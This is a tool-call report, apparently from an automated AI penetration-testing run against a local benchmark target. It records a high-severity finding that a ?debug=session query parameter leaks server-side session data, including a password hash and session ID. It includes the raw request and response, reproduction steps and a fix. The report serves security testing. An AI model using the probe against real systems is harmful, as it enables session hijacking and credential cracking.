# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Call ID**: 3MsOkR97rSt64ubRVMfqu6Nt9xc
- **Identifier**: report_session_debug_leak

## Parameters

### Parsed Parameters (YAML)

``````````yaml
evidence: '响应尾部：<!-- Server-Side Session Content: {''_permanent'': True, ''username'': ''test'', ''password_hash'': ''0cda9742a5f7afc070294c47d5058dc1ee5d5e88141d2829cbbe0b7d0a9924ea'', ''user_id'': 1, ''session_id'': ''8oPDL2sLnPFeeshPftHYR_jp6JqrS4BHf8wCUNzXDU8''} -->，在 /login?debug=session、/dashboard?debug=session、/admin_panel?debug=session 均复现。'
parameter: GET 查询参数 debug=session
payload: ?debug=session
reproduction: 携带或不携带 Cookie 请求 GET /dashboard?debug=session 或 GET /login?debug=session，响应 HTML 末尾注释中出现 Server-Side Session Content 及完整会话字段；例如 username=test、user_id=1、session_id=8oPDL2sLnPFeeshPftHYR_jp6JqrS4BHf8wCUNzXDU8。
request: "GET /login?debug=session HTTP/1.1\r\nHost: 127.0.0.1:33001\r\nCookie: session=8oPDL2sLnPFeeshPftHYR_jp6JqrS4BHf8wCUNzXDU8\r\n\r\n"
response: "HTTP/1.1 200 OK\r\nServer: Apache/2.4.67 (Debian)\r\nContent-Type: text/html; charset=utf-8\r\n\r\n...<!--\nServer-Side Session Content:\n{'_permanent': True, 'username': 'test', 'password_hash': '0cda9742a5f7afc070294c47d5058dc1ee5d5e88141d2829cbbe0b7d0a9924ea', 'user_id': 1, 'session_id': '8oPDL2sLnPFeeshPftHYR_jp6JqrS4BHf8wCUNzXDU8'}\n-->"
runtime_id: a3f59bd8-9dda-4981-9295-47620fd6fc34
severity: high
solution: 生产环境移除 debug 参数分支与模板中的 session 输出；如需调试改为服务端日志且不包含口令哈希与会话标识；定期轮换 secret_key 与会话表。
summary: '任意可路由页面（/login、/dashboard、/admin_panel）加 ?debug=session 会在响应末尾输出 “Server-Side Session Content: {...}”，泄露服务端会话字典：username、password_hash（pbkdf2-sha256 100000 轮，可直接离线爆破）、user_id、session_id。未登录状态也可读取，属调试后门遗留。'
target: http://127.0.0.1:33001
title: debug=session 参数泄露服务端会话内容（含 password_hash、user_id、session_id） / Server-side session disclosure via debug=session
type: info-exposure
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "save_risk",
  "operation_status": "completed",
  "risk_hash": "bd6971629b2f5f03a2b660726d8338b6"
}

OBSERVATIONS:
[risk][HIGH] Server-side session disclosure via debug=session | Type: info-exposure


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-211545_pid659411/aispace/8_session_20261201_a3f59/task_react-http12700133001sometimes_the_a-3MsO6S0T/tool_calls/28_cybersecurity-risk_report_session_debug_leak/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-211545_pid659411/aispace/8_session_20261201_a3f59/task_react-http12700133001sometimes_the_a-3MsO6S0T/tool_calls/28_cybersecurity-risk_report_session_debug_leak/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-211545_pid659411/aispace/8_session_20261201_a3f59/task_react-http12700133001sometimes_the_a-3MsO6S0T/tool_calls/28_cybersecurity-risk_report_session_debug_leak/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-211545_pid659411/aispace/8_session_20261201_a3f59/task_react-http12700133001sometimes_the_a-3MsO6S0T/tool_calls/28_cybersecurity-risk_report_session_debug_leak/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-211545_pid659411/aispace/8_session_20261201_a3f59/task_react-http12700133001sometimes_the_a-3MsO6S0T/tool_calls/28_cybersecurity-risk_report_session_debug_leak/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-211545_pid659411/aispace/8_session_20261201_a3f59/task_react-http12700133001sometimes_the_a-3MsO6S0T/tool_calls/28_cybersecurity-risk_report_session_debug_leak/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-211545_pid659411/aispace/8_session_20261201_a3f59/task_react-http12700133001sometimes_the_a-3MsO6S0T/tool_calls/28_cybersecurity-risk_report_session_debug_leak/manifest.json)
